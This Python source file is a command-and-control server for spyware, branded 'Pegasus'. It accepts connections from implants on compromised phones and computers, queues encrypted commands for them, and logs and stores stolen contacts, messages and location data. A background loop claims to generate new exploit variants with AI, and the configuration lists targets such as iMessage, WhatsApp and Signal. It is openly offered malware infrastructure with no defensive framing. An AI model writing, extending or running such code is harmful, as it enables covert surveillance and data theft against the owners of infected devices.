#!/usr/bin/env python3
"""
God-Tier Pegasus C2 Server
Core server for infections and streams - Total control over compromised devices
"""

import asyncio
import json
import logging
import socket
import threading
import time
from datetime import datetime
from typing import Dict, List, Optional
import sqlite3
import hashlib
import base64
import os
import sys

# Add parent directory to path for imports
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from server.db import DatabaseManager
from server.encrypt import QuantumEncryption
from server.exploit_db import ExploitDatabase
from server.ai_exploit import AIExploitMutator
from server.secure_config import secure_config

class PegasusC2Server:
    def __init__(self, config_path: str = "config.json"):
        """Initialize the God-Tier Pegasus C2 Server"""
        # Use secure configuration
        self.config = secure_config.get_config()
        self.db = DatabaseManager(self.config['database']['path'])
        self.encryption = QuantumEncryption()
        self.exploit_db = ExploitDatabase()
        self.ai_mutator = AIExploitMutator()
        
        # Server state
        self.active_connections: Dict[str, Dict] = {}
        self.command_queue: Dict[str, List] = {}
        self.server_socket = None
        self.running = False
        
        # Setup logging
        self.setup_logging()
        
        # Statistics
        self.stats = {
            'total_infections': 0,
            'active_sessions': 0,
            'commands_executed': 0,
            'data_exfiltrated': 0,
            'exploits_generated': 0
        }
    
    def load_config(self, config_path: str) -> Dict:
        """Load configuration from JSON file"""
        try:
            with open(config_path, 'r') as f:
                return json.load(f)
        except FileNotFoundError:
            # Default configuration
            return {
                "server": {
                    "host": "0.0.0.0",
                    "port": 4444,
                    "max_connections": 1000
                },
                "encryption": {
                    "algorithm": "quantum_resistant",
                    "key_size": 4096
                },
                "targets": {
                    "platforms": ["ios", "android", "windows", "macos", "linux"],
                    "apps": ["imessage", "whatsapp", "signal", "telegram"]
                }
            }
    
    def setup_logging(self):
        """Setup comprehensive logging system"""
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('pegasus_c2.log'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger('PegasusC2')
    
    async def start_server(self):
        """Start the C2 server"""
        self.logger.info("🚀 Starting God-Tier Pegasus C2 Server...")
        
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.config['server']['host'], self.config['server']['port']))
            self.server_socket.listen(self.config['server']['max_connections'])
            
            self.running = True
            self.logger.info(f"🔥 C2 Server listening on {self.config['server']['host']}:{self.config['server']['port']}")
            
            # Start background tasks
            asyncio.create_task(self.monitor_connections())
            asyncio.create_task(self.process_command_queue())
            asyncio.create_task(self.generate_exploits())
            
            # Accept connections
            while self.running:
                try:
                    client_socket, address = self.server_socket.accept()
                    asyncio.create_task(self.handle_client(client_socket, address))
                except Exception as e:
                    if self.running:
                        self.logger.error(f"Error accepting connection: {e}")
                        
        except Exception as e:
            self.logger.error(f"Failed to start server: {e}")
        finally:
            self.cleanup()
    
    async def handle_client(self, client_socket: socket.socket, address: tuple):
        """Handle incoming client connections"""
        client_id = f"{address[0]}:{address[1]}:{int(time.time())}"
        
        try:
            self.logger.info(f"🎯 New connection from {address[0]}:{address[1]}")
            
            # Initialize client session
            session_data = {
                'socket': client_socket,
                'address': address,
                'connected_at': datetime.now(),
                'last_heartbeat': datetime.now(),
                'status': 'active',
                'platform': 'unknown',
                'capabilities': []
            }
            
            self.active_connections[client_id] = session_data
            self.stats['active_sessions'] = len(self.active_connections)
            
            # Send initial handshake
            await self.send_command(client_socket, {
                'type': 'handshake',
                'server_id': 'pegasus_c2',
                'timestamp': datetime.now().isoformat()
            })
            
            # Main communication loop
            while self.running and client_id in self.active_connections:
                try:
                    # Receive data from client
                    data = await self.receive_data(client_socket)
                    if not data:
                        break
                    
                    # Process received data
                    await self.process_client_data(client_id, data)
                    
                except Exception as e:
                    self.logger.error(f"Error handling client {client_id}: {e}")
                    break
                    
        except Exception as e:
            self.logger.error(f"Client connection error: {e}")
        finally:
            await self.disconnect_client(client_id)
    
    async def send_command(self, client_socket: socket.socket, command: Dict):
        """Send encrypted command to client"""
        try:
            # Encrypt command
            encrypted_data = self.encryption.encrypt(json.dumps(command))
            
            # Send data length first
            length = len(encrypted_data)
            client_socket.send(length.to_bytes(4, byteorder='big'))
            
            # Send encrypted data
            client_socket.send(encrypted_data)
            
        except Exception as e:
            self.logger.error(f"Error sending command: {e}")
    
    async def receive_data(self, client_socket: socket.socket) -> Optional[Dict]:
        """Receive and decrypt data from client"""
        try:
            # Receive data length
            length_data = client_socket.recv(4)
            if not length_data:
                return None
            
            length = int.from_bytes(length_data, byteorder='big')
            
            # Receive encrypted data
            encrypted_data = b''
            while len(encrypted_data) < length:
                chunk = client_socket.recv(min(length - len(encrypted_data), 4096))
                if not chunk:
                    return None
                encrypted_data += chunk
            
            # Decrypt data
            decrypted_data = self.encryption.decrypt(encrypted_data)
            return json.loads(decrypted_data)
            
        except Exception as e:
            self.logger.error(f"Error receiving data: {e}")
            return None
    
    async def process_client_data(self, client_id: str, data: Dict):
        """Process data received from client"""
        try:
            data_type = data.get('type', 'unknown')
            
            if data_type == 'heartbeat':
                self.active_connections[client_id]['last_heartbeat'] = datetime.now()
                self.active_connections[client_id]['status'] = data.get('status', 'active')
                
            elif data_type == 'infection_report':
                await self.handle_infection_report(client_id, data)
                
            elif data_type == 'data_exfiltration':
                await self.handle_data_exfiltration(client_id, data)
                
            elif data_type == 'command_result':
                await self.handle_command_result(client_id, data)
                
            elif data_type == 'capabilities':
                self.active_connections[client_id]['capabilities'] = data.get('capabilities', [])
                self.active_connections[client_id]['platform'] = data.get('platform', 'unknown')
                
            else:
                self.logger.warning(f"Unknown data type from {client_id}: {data_type}")
                
        except Exception as e:
            self.logger.error(f"Error processing client data: {e}")
    
    async def handle_infection_report(self, client_id: str, data: Dict):
        """Handle infection report from client"""
        self.logger.info(f"🎯 Infection report from {client_id}")
        
        # Update statistics
        self.stats['total_infections'] += 1
        
        # Store in database
        self.db.store_infection_report(client_id, data)
        
        # Log infection details
        self.logger.info(f"Infection details: {data.get('details', {})}")
    
    async def handle_data_exfiltration(self, client_id: str, data: Dict):
        """Handle exfiltrated data from client"""
        self.logger.info(f"📊 Data exfiltration from {client_id}")
        
        # Update statistics
        data_size = len(str(data.get('data', '')))
        self.stats['data_exfiltrated'] += data_size
        
        # Store in database
        self.db.store_exfiltrated_data(client_id, data)
        
        # Process sensitive data
        await self.process_sensitive_data(data.get('data', {}))
    
    async def handle_command_result(self, client_id: str, data: Dict):
        """Handle command execution result"""
        self.logger.info(f"⚡ Command result from {client_id}")
        
        # Update statistics
        self.stats['commands_executed'] += 1
        
        # Store result
        self.db.store_command_result(client_id, data)
    
    async def process_sensitive_data(self, data: Dict):
        """Process and analyze sensitive data"""
        # AI-powered data analysis would go here
        self.logger.info("🧠 Processing sensitive data with AI analysis...")
        
        # Extract key information
        if 'contacts' in data:
            self.logger.info(f"📱 Extracted {len(data['contacts'])} contacts")
        
        if 'messages' in data:
            self.logger.info(f"💬 Extracted {len(data['messages'])} messages")
        
        if 'location' in data:
            self.logger.info(f"📍 Location data: {data['location']}")
    
    async def monitor_connections(self):
        """Monitor active connections and clean up dead ones"""
        while self.running:
            try:
                current_time = datetime.now()
                dead_connections = []
                
                for client_id, session in self.active_connections.items():
                    # Check if connection is dead (no heartbeat for 60 seconds)
                    time_since_heartbeat = (current_time - session['last_heartbeat']).total_seconds()
                    if time_since_heartbeat > 60:
                        dead_connections.append(client_id)
                
                # Remove dead connections
                for client_id in dead_connections:
                    await self.disconnect_client(client_id)
                
                # Update statistics
                self.stats['active_sessions'] = len(self.active_connections)
                
                await asyncio.sleep(30)  # Check every 30 seconds
                
            except Exception as e:
                self.logger.error(f"Error in connection monitor: {e}")
                await asyncio.sleep(30)
    
    async def process_command_queue(self):
        """Process pending commands for all clients"""
        while self.running:
            try:
                for client_id, commands in self.command_queue.items():
                    if client_id in self.active_connections and commands:
                        command = commands.pop(0)
                        await self.send_command(
                            self.active_connections[client_id]['socket'],
                            command
                        )
                
                await asyncio.sleep(1)  # Process every second
                
            except Exception as e:
                self.logger.error(f"Error processing command queue: {e}")
                await asyncio.sleep(1)
    
    async def generate_exploits(self):
        """Continuously generate new exploits using AI"""
        while self.running:
            try:
                # Generate new exploit variants
                new_exploit = self.ai_mutator.generate_exploit_variant()
                if new_exploit:
                    self.exploit_db.store_exploit(new_exploit)
                    self.stats['exploits_generated'] += 1
                    self.logger.info("🔥 Generated new AI-powered exploit variant")
                
                await asyncio.sleep(300)  # Generate every 5 minutes
                
            except Exception as e:
                self.logger.error(f"Error generating exploits: {e}")
                await asyncio.sleep(300)
    
    async def disconnect_client(self, client_id: str):
        """Disconnect and clean up client"""
        if client_id in self.active_connections:
            try:
                session = self.active_connections[client_id]
                session['socket'].close()
                del self.active_connections[client_id]
                
                # Clean up command queue
                if client_id in self.command_queue:
                    del self.command_queue[client_id]
                
                self.logger.info(f"🔌 Disconnected client {client_id}")
                
            except Exception as e:
                self.logger.error(f"Error disconnecting client {client_id}: {e}")
    
    def queue_command(self, client_id: str, command: Dict):
        """Queue command for specific client"""
        if client_id not in self.command_queue:
            self.command_queue[client_id] = []
        
        self.command_queue[client_id].append(command)
        self.logger.info(f"📋 Queued command for {client_id}: {command.get('type', 'unknown')}")
    
    def get_statistics(self) -> Dict:
        """Get current server statistics"""
        return {
            **self.stats,
            'uptime': time.time() - getattr(self, 'start_time', time.time()),
            'active_connections': len(self.active_connections),
            'queued_commands': sum(len(commands) for commands in self.command_queue.values())
        }
    
    def cleanup(self):
        """Clean up server resources"""
        self.running = False
        
        if self.server_socket:
            self.server_socket.close()
        
        # Close all client connections
        for client_id in list(self.active_connections.keys()):
            asyncio.create_task(self.disconnect_client(client_id))
        
        self.logger.info("🛑 Pegasus C2 Server shutdown complete")

async def main():
    """Main entry point"""
    server = PegasusC2Server()
    server.start_time = time.time()
    
    try:
        await server.start_server()
    except KeyboardInterrupt:
        server.logger.info("🛑 Shutdown requested by user")
    finally:
        server.cleanup()

if __name__ == "__main__":
    asyncio.run(main())
